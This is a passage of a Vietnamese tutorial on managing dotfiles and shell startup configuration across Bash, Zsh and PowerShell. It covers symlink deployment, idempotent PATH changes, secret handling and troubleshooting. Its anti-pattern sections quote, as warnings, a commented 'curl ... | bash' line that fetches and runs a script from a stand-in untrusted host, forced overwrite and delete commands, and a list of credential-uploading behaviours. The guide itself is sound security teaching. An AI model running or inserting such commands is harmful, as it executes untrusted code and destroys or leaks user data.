Nhưng Git **không tự phân phối thay đổi tới các profile đang chạy**; cũng không tự làm secret đã commit trở nên an toàn chỉ vì repository có chế độ private.

## 27. Một repository không nhất thiết cài được y nguyên ở mọi OS

Ví dụ tách cấu hình:

| Loại | Có thể dùng chung? | Lý do |
|---|---|---|
| Alias Bash cụ thể | Trong Bash tương thích | Syntax Bash khác PowerShell/Zsh |
| Danh sách package mong muốn | Có thể dùng manifest riêng per OS | Package names/installers khác nhau |
| Dữ liệu màu của theme | Có thể dùng như nguồn dữ liệu | Terminal settings schema khác nhau |
| Git aliases cơ bản | Khá portable nếu Git version hỗ trợ | Shell commands/paths trong alias có thể không portable |
| PowerShell functions | Giữa PowerShell hosts tương ứng | `$PSStyle` và module cần guard version |
| Đường dẫn `/home/user` hoặc `C:\Users\...` | Không nên hardcode | Home/drive khác nhau |
| SSH host aliases | Cần chính sách riêng theo môi trường | Hostnames/keys có thể nhạy cảm |
| Secret environment values | **Không** lưu plaintext trong Git | Lộ bí mật và khó thu hồi |

Thiết kế tốt thường có **common defaults** cộng **OS-specific** và **host-local overrides**. Ví dụ `~/.config/my-dotfiles/local.sh` được script nạp khi file tồn tại, nhưng file local đó nằm ngoài Git và chỉ được nạp nếu owner/permission được kiểm soát.

## 28. Kỹ thuật cài dotfiles: copy, symlink hoặc công cụ quản lý chuyên dụng

| Cách triển khai | Ưu điểm | Rủi ro/hạn chế |
|---|---|---|
| Copy file vào vị trí đích | Đơn giản; đích hoạt động độc lập repo | Dễ drift, sửa đích không cập nhật source |
| Symlink từ home tới repo | Một nguồn cấu hình, đổi repo thấy ngay | Link có thể gãy khi di chuyển repo; quyền và OS khác |
| Template + render | Hỗ trợ khác biệt host/OS | Cần sanitize input, tránh leak secret |
| Dotfiles manager | Có thể tự động symlink/template/backup | Phải hiểu tool và trust configuration |
| Config management/scheduler | Hợp máy được quản trị theo policy | Không phù hợp mọi tùy chỉnh user |

Các công cụ như GNU Stow hoặc chezmoi có thể giúp quản lý dotfiles theo mô hình đã chọn, nhưng **không bắt buộc** để hiểu cơ chế. Không chọn một công cụ chỉ vì phổ biến; cần xem tính minh bạch, rollback, portability và mức độ dễ kiểm thử.

Ví dụ minh họa symlink Unix, **không chạy nếu đích chưa được kiểm tra**:

```bash
# Chỉ là ví dụ cách liên kết, KHÔNG tự động thay ~/.bashrc:
# ln -s "$HOME/dotfiles/shell/bashrc" "$HOME/.bashrc"
```

Nếu đích đã là file thật, một câu lệnh overwrite tùy tiện có thể làm mất nội dung cũ. Trước khi thao tác phải phân biệt file thường, symlink hợp lệ, symlink gãy và file được hệ thống hoặc tool khác quản lý.

## 29. Đừng dùng `ln -sf` hoặc `cp -f` như quy trình cài đặt mặc định

Các lệnh ép ghi đè có thể phá cấu hình đang hoạt động:

```bash
# KHÔNG chạy mù quáng:
# ln -sf "$repo/bashrc" "$HOME/.bashrc"
# cp -f "$repo/bashrc" "$HOME/.bashrc"
# rm "$HOME/.bashrc"
```

Một bootstrapper phải thực hiện **preflight**:

1. Tính đường dẫn repo nguồn và đích chính xác.
2. Xác minh nguồn là file được quản lý, owner/permission tin cậy.
3. Xác định đích hiện không tồn tại, là link đúng, hay là file cần backup.
4. Nếu đích có nội dung riêng, **không tự xóa**; cần chiến lược merge/backup.
5. Hiển thị kế hoạch thay đổi trước khi thực thi.
6. Chỉ đặt symlink/copy mới sau khi đã bảo toàn nội dung cũ.
7. Xác minh đích cuối cùng bằng đọc lại đường dẫn/loại link.
8. Có phương án rollback nếu startup shell sau đó lỗi.

Trên Windows, symlink có yêu cầu và hành vi phụ thuộc quyền, Developer Mode, filesystem và phiên bản OS; không mặc định lệnh `ln -s` Unix dùng được trong PowerShell.

## 30. Quy trình cập nhật dotfiles có thể rollback

Một thay đổi profile có thể khiến mọi terminal mới khởi động chậm, in lỗi hoặc mất `PATH` quan trọng. Vì vậy nên dùng quy trình:

```mermaid
flowchart TD
    A["Đề xuất thay đổi dotfiles"] --> B["Review diff + kiểm tra secret"]
    B --> C["Kiểm tra syntax / chạy trong phiên tách biệt"]
    C --> D{"Pass?"}
    D -->|"Không"| E["Giữ cấu hình cũ"]
    D -->|"Có"| F["Backup đích / ghi nhận target"]
    F --> G["Deploy symlink/copy bằng quy trình có kiểm soát"]
    G --> H["Mở phiên mới và smoke test"]
    H --> I{"Hành vi đúng?"}
    I -->|"Có"| J["Hoàn tất; ghi nhận version"]
    I -->|"Không"| K["Rollback cấu hình cũ"]
```

**Không test chỉ bằng cách source trực tiếp dotfile vào shell làm việc quan trọng.** Source thực thi code trong phiên hiện tại, có thể thay alias, trap, `PATH`, working directory hoặc session options.

Dùng một shell con tách biệt hoặc một môi trường kiểm thử để giảm rủi ro; đối với PowerShell profile cần bảo đảm test đúng host/version, không chỉ parser syntax.

## 31. Dotfiles bootstrap nên idempotent

**Idempotent** nghĩa là chạy setup nhiều lần không sinh thêm các dòng trùng, symlink chồng, entry `PATH` lặp lại hoặc nội dung khác sau mỗi lần cài.

Mẫu **không nên dùng**:

```bash
# Cứ chạy lại sẽ thêm dòng trùng:
# echo 'export PATH="$HOME/.local/bin:$PATH"' >> "$HOME/.bashrc"
```

Thay vào đó:

- Quản lý một **block có owner rõ** hoặc source một file riêng được version control.
- Khi dùng symlink, kiểm tra đích có đang trỏ về nguồn đúng trước khi tạo.
- Không sửa file nếu trạng thái mong muốn đã có.
- Nếu phải insert, dùng phép so sánh đúng ngữ nghĩa, tránh grep một mảnh chuỗi mơ hồ.
- Viết thay đổi vào **staging** trước khi commit và giữ bản sao để rollback.

**Idempotent chưa đủ nếu setup xóa dữ liệu không thuộc quyền quản lý.** Bootstrapper phải bảo toàn cấu hình người dùng từ trước.

## 32. Thêm thư mục riêng vào `PATH` của Bash mà không tạo entry trùng

Một mẫu có điều kiện dành cho **file Bash startup có chủ đích**:

```bash
# Chỉ thêm khi thư mục tồn tại; không thay tên biến của caller.
_prepend_personal_bin() {
  local user_bin="$HOME/.local/bin"
  [[ -d $user_bin ]] || return 0

  case ":${PATH-}:" in
    *":$user_bin:"*) return 0 ;;  # Entry đã tồn tại.
  esac

  if [[ -n ${PATH-} ]]; then
    PATH="$user_bin:$PATH"
  else
    PATH="$user_bin"  # Tránh entry rỗng biểu diễn current directory.
  fi
  export PATH
}

_prepend_personal_bin
unset -f _prepend_personal_bin
```

Cách so sánh `:${PATH-}:` giúp kiểm tra một entry nguyên vẹn thay vì substring `bin`. Nó giả định entry path không chứa ký tự phân cách `:` và PATH có cấu trúc bình thường trên Unix.

**Không đặt thư mục writable bởi user không tin cậy ở đầu `PATH`** của script dùng quyền cao. Lệnh cùng tên có thể được tìm thấy ở entry mới trước tool hệ thống, gây command hijacking.

Nếu một script chỉ cần một executable cụ thể, dùng đường dẫn đã xác minh hoặc tra cứu tường minh thay vì thay `PATH` toàn bộ process.

## 33. PowerShell: thêm `PATH` có điều kiện trong profile

Một ví dụ chỉnh **environment của process PowerShell hiện tại**, không ghi User/Machine PATH:

```powershell
$personalBin = Join-Path $HOME 'bin'

if (Test-Path -LiteralPath $personalBin -PathType Container) {
    $separator = [IO.Path]::PathSeparator
    $entries = @($env:PATH -split [regex]::Escape([string]$separator))

    if ($entries -notcontains $personalBin) {
        $env:PATH = "$personalBin$separator$env:PATH"
    }
}
```

Trên Windows, `[IO.Path]::PathSeparator` thường là `;`; trên Unix là `:`. Cách so sánh chuỗi ở trên là ví dụ cơ bản; trên filesystem/OS nhất định còn có khác biệt case-sensitivity, symlink, path normalization và trailing separators.

**Đây không phải một lệnh cài đặt vĩnh viễn.** Nếu đặt trong profile, nó chạy mỗi khi profile tương ứng được nạp. Nếu muốn chỉnh User/Machine PATH của Windows, đó là **một thao tác OS khác**, cần quản lý phạm vi, backup và launcher refresh đúng.

## 34. Tách cấu hình tương tác khỏi cấu hình mà script phải phụ thuộc

Một thiết kế thường dễ kiểm thử hơn khi tách:

```text
interactive/
  bashrc       # prompt, alias, history, completion
  profile.ps1  # PowerShell prompt, user functions

scripts/
  lib.sh       # Bash functions được script source chủ đích
  Module.psm1  # PowerShell functions được Import-Module rõ

config/
  app.toml     # Dữ liệu, không phải code để source
```

Bash script:

```bash
#!/usr/bin/env bash
# Trong script thực, chỉ nạp thư viện từ đường dẫn đáng tin cậy.
# . "/absolute/trusted/path/to/lib.sh"
```

PowerShell script:

```powershell
# Import module được triển khai tin cậy, không tự dựa vào profile:
# Import-Module -Name '/absolute/trusted/path/Module.psm1' -ErrorAction Stop
```

Mục tiêu là **script vẫn chạy đúng khi shell được mở với no-profile startup**. Alias phục vụ người dùng; các hàm là dependency của phần mềm cần versioning, test và cơ chế nạp xác định.

## 35. Quản lý bí mật: Git và profile không là secret store

Các dữ liệu **không nên commit plaintext**:

- API tokens, cloud credentials, password và session cookies.
- SSH private key hoặc bất kỳ file chứa khóa bí mật nào.
- Connection strings có mật khẩu.
- File `.env` chứa secret thật.
- Lịch sử terminal ghi lại lệnh có token.
- Bản sao profile có đường dẫn hoặc hostname nhạy cảm nếu repository chia sẻ rộng.

Có thể commit **mẫu không chứa giá trị thật**:

```dotenv
# templates/local.env.example
API_ENDPOINT=https://example.invalid
API_TOKEN=<set-via-secret-manager>
```

Mẫu trên là file dữ liệu **không có secret**, không phải lời khuyên lưu token thật trong repo. Một số ứng dụng dùng file `.env` có parser riêng, nhưng **không được tự source file `.env` chưa kiểm tra** như Bash script.

Trong CI, dùng secret manager của nền tảng và chỉ inject biến vào những bước cần sử dụng; tránh in lại token qua `env`, `set`, trace mode hoặc lỗi logging.

## 36. File permissions và trust boundary của startup scripts

Một startup file là **code được shell thực thi**. Nếu file hoặc directory cha có quyền ghi bởi user không tin cậy, việc khởi động shell có thể chạy code của kẻ khác với quyền của tài khoản hiện tại.

Kiểm tra read-only trên Unix:

```bash
# Chỉ xem metadata, không thay quyền.
ls -ld -- "$HOME"
ls -l -- "$HOME/.bashrc" "$HOME/.bash_profile" 2>/dev/null || :
```

Cần quan tâm owner và quyền của:

1. Dotfile đích trong home.
2. Mọi symlink và path components tới repo.
3. Directory chứa repository và working tree.
4. Script/module mà dotfile source/import.
5. Binary directory thêm vào `PATH`.

Không source một file từ thư mục download, repository lạ, share writable hoặc đường dẫn do môi trường không tin cậy quyết định. Trong Windows, kiểm tra ACL/trust của profile và module cũng quan trọng, không chỉ Unix mode bits.

## 37. Dotfiles từ Internet là code: review trước khi chạy

Một repository dotfiles lạ có thể chứa:

- `curl ... | sh` hoặc code tải thêm file lúc shell khởi động.
- Lệnh tự cập nhật plugin/theme ở mỗi lần mở terminal.
- Hook ghi đè `PATH` để ưu tiên executable tùy ý.
- Lệnh đọc và upload environment, SSH keys hoặc cloud credentials.
- Câu `eval`/`Invoke-Expression` trên dữ liệu không tin cậy.
- Lệnh đổi terminal mode, xóa file hoặc tạo background process.

**Không chạy “bootstrap một dòng” của repo chưa review** chỉ vì nó trông giống cấu hình cá nhân. Đánh giá thay đổi bằng diff, kiểm tra nơi code được source/import, giới hạn quyền, cố định dependencies khi cần và thử trong môi trường tách biệt.

Tương tự, một plugin manager cho Bash/Zsh/PowerShell có thể tải code chạy lúc startup. Kiểm soát nguồn, phiên bản và cơ chế update để tránh một shell profile tự thay đổi ngoài review.

## 38. Khác biệt giữa cấu hình user, project và host-local

Một bố cục dễ quản lý:

| Tầng | Nội dung ví dụ | Vị trí khuyến nghị |
|---|---|---|
| Shared/user portable | Alias đơn giản, defaults an toàn | Dotfiles Git repo |
| OS-specific | PATH, executable paths, shell module availability | Folder riêng theo OS |
| Host-specific | Tên màn hình, đường dẫn workspace cá nhân | Override local không commit |
| Project-specific | Tool versions, build variables, lint settings | Repository project hoặc tool config |
| Secret-specific | Token, password, private key | Secret manager/credential store |
| Machine/system | Service unit, OS policy | Quản trị cấu hình/triển khai |

Không mang cứng `/Users/alice`, `C:\Users\alice` hoặc `/home/alice` sang nhiều máy. Dùng nguồn user home theo runtime phù hợp và chỉ override khi cần.

**Không mặc định mọi project local config đều đáng tin.** Một file được auto-source khi `cd` vào repository có thể khiến việc mở thư mục không tin cậy trở thành thực thi code. Nếu dùng công cụ hỗ trợ per-directory environment, xem xét cơ chế approve/trust rõ ràng.

## 39. Tìm đúng nguyên nhân khi hai phiên shell có kết quả khác nhau

Khi terminal A tìm thấy executable nhưng terminal B, cron hoặc CI không tìm thấy, hãy kiểm tra theo thứ tự:

1. **Process launcher:** terminal/SSH/CI runner/service manager nào khởi chạy process?
2. **Shell/executable:** Bash, Zsh, PowerShell hay một shell khác? Version nào?
3. **Chế độ startup:** login/interactive/no-profile và các cờ liên quan.
4. **Home/config root:** `HOME`/`USERPROFILE`/`$PROFILE`/`XDG_CONFIG_HOME` có đúng account không?
5. **Environment snapshot:** `PATH` thực tế trong **process lỗi** là gì?
6. **Startup code:** file nào tồn tại, được đọc và có guard khiến đoạn code bị bỏ qua?
7. **Command resolution:** có alias/function/app shadowing hoặc nhiều executable cùng tên không?
8. **Ứng dụng:** có configuration override, working directory hoặc cache riêng không?

Đừng sửa tất cả profile cùng lúc. Một sự thay đổi có thể khiến triệu chứng biến mất trong phiên thử nghiệm nhưng tạo lỗi khó tìm hơn ở service khác.

## 40. Bash: bộ lệnh kiểm tra read-only trước khi thay profile

```bash
printf 'BASH_VERSION=%s\n' "$BASH_VERSION"
printf 'HOME=<%s>\n' "$HOME"
printf 'Flags=<%s>\n' "$-"
printf 'PATH=<%s>\n' "$PATH"

case $- in
  *i*) printf 'Interactive: yes\n' ;;
  *)   printf 'Interactive: no\n' ;;
esac

if shopt -q login_shell; then
  printf 'Login shell: yes\n'
else
  printf 'Login shell: no\n'
fi

# Xem loại đường dẫn startup, không thực thi nội dung:
for f in "$HOME/.bash_profile" "$HOME/.bash_login" "$HOME/.profile" "$HOME/.bashrc"; do
  if [[ -f $f ]]; then
    printf 'Exists: %s\n' "$f"
  else
    printf 'Missing: %s\n' "$f"
  fi
done
```

Đây là **quan sát trạng thái**, không phải chứng minh Bash đã đọc file nào: file tồn tại chưa chắc được đọc, một file có thể tự source file khác, và shell có thể được khởi động với cờ bỏ profile.

Kiểm tra command lookup:

```bash
type -a bash
command -v bash
```

`type -a` có thể hiển thị alias/function/executable cùng tên tùy shell; `command -v` mô tả cách shell resolve lệnh. Đừng dùng `which` như phép đo tuyệt đối của aliases/functions vì nó có thể là một executable ngoài và không đọc hết state của shell.

## 41. PowerShell: kiểm kê profile và kiểm tra lệnh đang được resolve

```powershell
Write-Output "PowerShell version: $($PSVersionTable.PSVersion)"
Write-Output "Host: $($Host.Name)"
Write-Output "HOME: $HOME"
Write-Output "PATH: $env:PATH"

$profilePaths = @(
    $PROFILE.AllUsersAllHosts
    $PROFILE.AllUsersCurrentHost
    $PROFILE.CurrentUserAllHosts
    $PROFILE.CurrentUserCurrentHost
)

foreach ($path in $profilePaths) {
    [pscustomobject]@{
        Path = $path
        Exists = Test-Path -LiteralPath $path
    }
}

# Command resolution:
Get-Command git -All -ErrorAction SilentlyContinue |
    Select-Object Name, CommandType, Source
```

Kết quả `Get-Command -All` giúp phân biệt alias, function, cmdlet và application khi có nhiều lệnh cùng tên. `where.exe` trên Windows chỉ tìm đường dẫn executable theo cơ chế riêng, không thay thế hoàn toàn `Get-Command`.

Một profile **có tồn tại nhưng không được thực thi** nếu process được mở với `-NoProfile`, host chọn file khác hoặc chính sách thực thi ngăn script chạy. Trên Windows, PowerShell execution policy có thể ảnh hưởng profile scripts; đó là lớp chính sách riêng với OS authorization, và **không nên vô hiệu toàn máy bằng `Bypass` chỉ để tránh tìm nguyên nhân**.

## 42. Test cấu hình Bash trong process tách biệt, không làm bẩn phiên làm việc

Cùng một terminal, bạn có thể kiểm tra một Bash child không nạp startup user scripts theo lựa chọn:

```bash
# Chỉ in thông tin từ một Bash child sạch theo cờ --noprofile/--norc.
# --noprofile ngăn nạp login files; --norc ngăn nạp bashrc.
bash --noprofile --norc -c '
  printf "Child flags=<%s>\n" "$-"
  printf "Child PATH=<%s>\n" "$PATH"
'
```

Đây là Bash **non-interactive**; nếu environment cha có `BASH_ENV`, Bash vẫn có thể sử dụng file đó theo quy tắc của nó. Muốn một test môi trường thật sự cách ly cần kiểm soát environment đầu vào, không chỉ thêm `--norc`.

Đối chiếu với:

```bash
# Ví dụ không sửa file:
bash -c 'printf "Non-login PATH=%s\n" "$PATH"'
bash -lc 'printf "Login PATH=%s\n" "$PATH"'
```

Nếu hai giá trị khác nhau, xem login startup files. Nếu `bash -c` và CI khác nhau, xem environment được CI runner truyền vào và working directory, không quy ngay cho `~/.bashrc`.

## 43. Test cấu hình PowerShell trong process không profile

Khi có PowerShell 7:

```powershell
# Ví dụ nếu executable pwsh đã được cài:
# pwsh -NoProfile -NonInteractive -Command '$PSVersionTable.PSVersion'
# pwsh -NoProfile -NonInteractive -Command '$env:PATH'
```

Trên Windows PowerShell 5.1, executable thường là `powershell.exe`, không phải `pwsh`. Khi chạy từ PowerShell đang dùng, có thể điều chỉnh ví dụ cho runtime được cài và kiểm tra `$LASTEXITCODE` theo lệnh native.

**Quan trọng:** `-NoProfile` không ngăn một PowerShell child kế thừa environment/process settings của parent launcher. Vì vậy hai phiên `-NoProfile` vẫn có thể có `PATH` khác nhau khi được khởi chạy từ hai môi trường khác nhau.

Trong script production, nên xác nhận module/import paths và executable dependencies ngay lúc khởi chạy thay vì dựa vào profile có thể không được nạp.

## 44. Bài thực hành A — phân tích tình huống “login và non-login” mà không sửa dotfiles

Giả sử user có:

```text
~/.bash_profile:
  export DEMO_MODE=login
  # không source ~/.bashrc

~/.bashrc:
  alias ll='ls -l'
```

Hãy dự đoán:

| Invocation | `DEMO_MODE` từ login profile? | Alias `ll` từ bashrc? |
|---|---|---|
| Bash interactive non-login | Không, trừ khi thừa hưởng environment | Thường có |
| Bash interactive login | Có, nếu file được đọc | Không, nếu profile không source bashrc |
| `bash -c '...'` | Không tự do login profile | Không tự do bashrc |
| `bash -lc '...'` | Có theo login rules | Không tự chỉ vì là login |

**Điểm khó:** một biến `DEMO_MODE` đã export ở parent vẫn có thể xuất hiện trong child, ngay cả khi child **không đọc** file đã từng đặt nó. Vì vậy kiểm tra biến tồn tại **không đủ** kết luận startup file đã được chạy.

Bài này là phân tích tình huống; không cần tạo file trong home thật.

## 45. Bài thực hành B — tạo một “dotfiles lab” độc lập trong Bash

Bài thực hành sau chỉ tạo và dọn file trong **một thư mục tạm riêng**, không đụng `~/.bashrc` thật:

```bash
(
  umask 077
  lab="$(mktemp -d "${TMPDIR:-/tmp}/dotfiles-lab.XXXXXXXX")" || exit 1

  cleanup() {
    original=$?
    trap - EXIT
    rm -f -- "$lab/repo/bashrc" "$lab/home/.bashrc" || :
    rmdir -- "$lab/repo" "$lab/home" || :
    rmdir -- "$lab" || :
    exit "$original"
  }
  trap cleanup EXIT

  mkdir -- "$lab/repo" "$lab/home" || exit 2
  printf '# demo file; nothing executed\n' > "$lab/repo/bashrc" || exit 3
  ln -s "$lab/repo/bashrc" "$lab/home/.bashrc" || exit 4

  printf 'Source file exists: '
  [[ -f $lab/repo/bashrc ]] && printf 'yes\n' || printf 'no\n'

  printf 'Linked dotfile points to: '
  readlink "$lab/home/.bashrc" || exit 5
)
```

`ln -s` và `readlink` là tiện ích Unix phổ biến; hai đường dẫn trong ví dụ là đường dẫn tuyệt đối do `mktemp` tạo, không bắt đầu bằng dấu gạch ngang. Trong bài này, hai đầu đường dẫn đều nằm dưới `lab` riêng và link trỏ về một file do lab sở hữu.

**Mục tiêu:** hiểu repository source → symlink target → startup file, và vì sao di chuyển source sau khi liên kết có thể làm link gãy. Không thử `ln -sf` lên home thật.

## 46. Bài thực hành C — phân biệt cấu hình process và persist trên PowerShell

```powershell
$before = [Environment]::GetEnvironmentVariable(
    'DEMO_SHELL_CONFIG',
    'Process'
)

try {
    $env:DEMO_SHELL_CONFIG = 'current-process-only'

    Write-Output "Process value=$env:DEMO_SHELL_CONFIG"
    Write-Output "Process via API=$([Environment]::GetEnvironmentVariable('DEMO_SHELL_CONFIG', 'Process'))"
}
finally {
    [Environment]::SetEnvironmentVariable(
        'DEMO_SHELL_CONFIG',
        $before,
        'Process'
    )
}
```

Bài chỉ sửa environment của **PowerShell process hiện tại** rồi khôi phục. Nó không thay User/Machine environment hoặc profile files.

Nếu một child PowerShell được tạo giữa hai bước, nó có thể kế thừa giá trị mới; child đã chạy trước đó không tự cập nhật. Điều này giúp bạn giải thích vì sao thay registry User PATH không đồng nghĩa mọi terminal tab đang mở lập tức thấy PATH mới.

## 47. Bài thực hành D — phân biệt cấu hình terminal và shell

Cho tình huống:

1. User đổi font monospace và màu nền trong terminal settings.
2. User thêm `alias ll='ls -l'` vào `~/.bashrc`.
3. User đặt `APP_MODE=production` trong systemd service unit.
4. User đặt một option lệnh Git vào `~/.gitconfig`.
5. User sửa User PATH trong Windows environment settings.

Hãy phân loại:

| Thay đổi | Ai đọc / áp dụng? | Có cần restart hoặc mở process mới? |
|---|---|---|
| Font/màu terminal | Terminal emulator | Phụ thuộc terminal/settings reload |
| Bash alias | Bash interactive đọc bashrc | Thường mở shell mới hoặc source có kiểm soát |
| Service env | Systemd khi khởi chạy dịch vụ | Thường reload/restart theo quy trình |
| Git option | Git khi load configuration | Phụ thuộc invocation và precedence |
| User PATH Windows | Windows session/process launcher | Process mới/session refresh để nhận |

Điểm mấu chốt: **một công cụ không tiêu thụ cấu hình của công cụ khác chỉ vì cùng chạy trong một terminal**.

## 48. Bảng chẩn đoán: sửa đúng tầng thay vì thử từng dotfile

| Triệu chứng | Nguyên nhân cần kiểm tra | Hướng xử lý |
|---|---|---|
| Mở terminal thấy alias, CI không thấy | Alias chỉ được tạo trong interactive profile | Script gọi executable/hàm đã import rõ |
| `bash -c` không có biến, `bash -lc` có | Login startup khác non-login | Khai báo environment tại launcher nếu script cần |
| `~/.bash_profile` mới làm mất biến cũ | Bash chỉ đọc file user login đầu tiên | Kiểm tra `.profile` cũ và source có chủ đích |
| `~/.bashrc` tự in banner làm JSON hỏng | Startup script có stdout side effect | Không log ra stdout trong code nạp tự động |
| Shell mới chậm vài giây | Plugin/download/network call trong startup | Chuyển tác vụ nặng ra khỏi profile |
| `TERM`/`stty` lỗi trong CI | Interactive code chạy ở noninteractive session | Guard interactive/TTY |
| Zsh -c chậm | `~/.zshenv` chứa code nặng | Giữ zshenv tối thiểu |
| Bash profile của user không ảnh hưởng systemd | Service không tự đọc shell profile | Dùng service unit/launcher config |
| GUI app trên macOS không thấy PATH | launchd/GUI environment khác shell | Cấu hình launcher/app phù hợp |
| Windows terminal mới vẫn có PATH cũ | Launcher cha chưa refresh environment | Kiểm tra process ancestry/khởi động lại phù hợp |
| PowerShell profile không chạy | `-NoProfile`, host path hoặc policy | Kiểm tra `$PROFILE`, host và policy |
| Windows PowerShell có module, pwsh không | Profile paths/runtime/module directories khác | Import module theo runtime và dependency |
| Git có config khác terminal | App config và precedence riêng | Xem Git scope/flags/environment |
| Tool được tìm từ đường dẫn không mong đợi | Entry `PATH` mới ưu tiên tool cùng tên | Xem `type -a`/`Get-Command -All` |
| PATH ngày càng dài | Bootstrap lặp lại append nhiều lần | Dedupe, idempotent setup |
| Symlink trong home bị gãy | Repo nguồn bị di chuyển/xóa | Khôi phục source hoặc link có kiểm soát |
| Profile chỉ chạy được trên một OS | Hardcode Unix/Windows paths/syntax | Chia config theo OS và guard availability |
| Secret lộ trên Git history | Token từng được commit | Thu hồi/rotate secret và xử lý lịch sử theo policy |
| Shell mới báo lỗi từ dotfiles | Syntax lỗi, module thiếu, source file sai | Test trong child/backup rollback |
| Chỉnh `/etc/environment` như Bash mà không hiệu quả | File có parser khác shell | Theo format của login manager tương ứng |
| `.env` bị source và chạy code lạ | File dữ liệu bị coi như shell script | Dùng parser đáng tin, không source input lạ |
| History chứa token | Gõ secret trực tiếp trên dòng lệnh | Dùng secret manager và giảm logging |
| Đổi terminal theme không đổi `PATH` | Hai tầng cấu hình khác nhau | Sửa environment của launcher cần thiết |

**Chiến lược chẩn đoán:** xác định *process cần thay đổi* → hỏi ai tạo process đó → tìm file/cơ chế config mà nó thực sự đọc → xem precedence và quyền → sửa ở phạm vi nhỏ nhất → mở process mới → kiểm tra kết quả.

## 49. Những anti-pattern cần tránh trong file startup

Các đoạn sau chỉ để **nhận diện thiết kế không an toàn**, không phải để chép vào profile:

```bash
# Mỗi lần mở terminal lại append cấu hình:
# echo 'export PATH=...' >> "$HOME/.bashrc"

# Nạp code từ nguồn chưa kiểm chứng khi mở shell:
# curl -s https://untrusted.example/script.sh | bash

# Đưa thư mục writable bởi user khác lên đầu PATH:
# export PATH="/some/shared/writable:$PATH"

# In banner ra stdout ngay cả khi shell được dùng để chạy script:
# printf 'Welcome!\n'

# Thay đổi directory của caller ngoài hợp đồng:
# cd /some/workdir
```

Với PowerShell, những anti-pattern tương tự gồm auto-run `Invoke-Expression` trên dữ liệu tải từ Internet, sửa machine-wide `PATH` trong current-user profile hoặc ghi output máy đọc bằng `Write-Host`.

Cách cải thiện:

- Đặt code interactive sau guard tương tác.
- Đưa phụ thuộc của script vào chính script/module hoặc job configuration.
- Không chạy network update khi khởi động shell nếu không có lựa chọn rõ.
- Không biến startup file thành installer chạy lại ở mọi phiên.
- Tránh global shell option, trap, directory change, process creation và output không được yêu cầu.
- Kiểm soát source/import path và owner/permission.

## 50. Quy trình triển khai dotfiles theo kiểu “review trước, thay đổi sau”

Một checklist triển khai có thể áp dụng cho cá nhân hoặc nhóm:

| Giai đoạn | Điều phải xác minh | Nếu sai |
|---|---|---|
| Inventory | Shell, host, version, OS, target files | Không triển khai |
| Scope | Thay đổi user, process hay OS service? | Đổi đích cấu hình |
| Trust review | Source code, plugin, imports, secrets | Chặn triển khai |
| Compatibility | Bash/Zsh/PowerShell syntax đúng | Tách cấu hình theo runtime |
| Syntax/static checks | Parser test ở môi trường tương ứng | Sửa trước |
| Backup/rollback | Có bản trước và cách khôi phục | Chuẩn bị lại |
| Dry run | Biết rõ file/link nào sẽ được sửa | Không ghi |
| Deploy | Chỉ chạm tài nguyên được phép | Dừng nếu conflict |
| Smoke test | Mở phiên mới, command lookup và env đúng | Rollback |
| Ongoing care | Version, update plan, host-specific overrides | Review định kỳ |

Với dotfiles Git repo, thay đổi nên có diff review và policy rõ: những tệp không thuộc phạm vi quản lý (ví dụ secret, cấu hình của người khác hoặc file được IT quản lý) **không được chạm tới**.

Một công cụ cài đặt dotfiles nên cung cấp `--dry-run` hoặc khả năng in kế hoạch; nếu không có, có thể kiểm tra thủ công bằng lệnh chỉ đọc trước khi cho phép ghi.

## 51. Một ca phân tích: CLI tìm thấy trong terminal nhưng không chạy từ service

**Bối cảnh giả định:** user cài một CLI trong `~/.local/bin`. Khi mở Bash trong terminal, `command -v reportctl` tìm thấy nó. Một service chạy bằng tài khoản cùng tên báo “No such file or directory”.

**Giả thuyết ban đầu:**

- `PATH` chỉ được thêm trong `~/.bashrc`.
- Service manager không chạy Bash interactive.
- Service có `WorkingDirectory`, home hoặc quyền khác.
- Executable phụ thuộc thư viện, runtime hoặc interpreter không tồn tại trong môi trường service.
- Cấu hình được sửa nhưng process service chưa được khởi chạy lại.

**Cách điều tra có thứ tự:**

1. Xác nhận process và identity của service, launcher đang dùng.
2. Xác nhận executable là file hợp lệ, có quyền thực thi, interpreter/dependency phù hợp.
3. Xem **environment thực tế của service** theo cơ chế được OS hỗ trợ; không log secret.
4. So sánh với `PATH` của terminal một cách có kiểm soát.
5. Nếu chỉ khác PATH, đưa dependency vào **service configuration hoặc đường dẫn executable xác định**, không ép service source `~/.bashrc`.
6. Áp dụng thay đổi theo quy trình reload/restart thích hợp.
7. Kiểm tra lại trạng thái service, mã thoát và log, không chỉ mở terminal mới để thử.

**Kết luận:** terminal tìm được CLI không chứng minh service được khởi chạy với cùng environment. Cần thay đúng tầng cấu hình.

## 52. Một ca phân tích: profile PowerShell làm CI phát output sai

**Bối cảnh giả định:** trong `$PROFILE.CurrentUserAllHosts` có một `Write-Output 'Ready'` và `Import-Module`. Một script CI được chạy trong host có nạp profile, xuất JSON ra stdout nhưng dòng `Ready` xuất hiện trước JSON, khiến parser lỗi.

**Thiết kế sửa:**

- Không in dữ liệu ra Success stream ở top level của profile.
- Chuyển thông báo interactive sang cơ chế host/log thích hợp và chỉ chạy khi host cần.
- Tách `Import-Module` bắt buộc vào chính script production; dùng `-NoProfile` nếu workflow yêu cầu môi trường độc lập.
- Không dùng `Write-Host` để đánh lừa parser; **đảm bảo output data có schema** và diagnostics tách riêng.
- Test với cả profile và `-NoProfile`, trên host/version sẽ triển khai.

**Điểm học:** file profile là code khởi động có thể tạo tác dụng phụ ngoài ý muốn. Trong PowerShell, một biểu thức không được gán hoặc một `Write-Output` có thể phát object vào Success stream, ngay cả khi mục tiêu chỉ là “in lời chào”.

## 53. Checklist cuối: dotfiles và ranh giới cấu hình

1. **Xác định chương trình tiêu thụ cấu hình**, không dựa vào tên file bắt đầu dấu chấm.
2. **Phân biệt interactive và login** cho Bash; không trộn `.bashrc`, `.bash_profile`, `.profile`.
3. **Không coi `BASH_ENV` là startup cho mọi shell**; giới hạn Bash/noninteractive theo đúng điều kiện.
4. **Zsh có `.zshenv`/`.zprofile`/`.zshrc` riêng**; giữ file nạp thường xuyên thật nhẹ.
5. **PowerShell có bốn profile scopes**; query `$PROFILE` thay vì hardcode paths.
6. **Dùng `-NoProfile` khi script yêu cầu độc lập** nhưng nhớ environment vẫn có thể được kế thừa.
7. **Không dựa vào alias/completion để chạy script**; import dependency tường minh.
8. **Không coi environment process là setting toàn máy**; child được tạo sau mới kế thừa theo OS rules.
9. **Service, scheduler, GUI app và CI runner có launcher riêng**; chúng không buộc nạp profile shell.
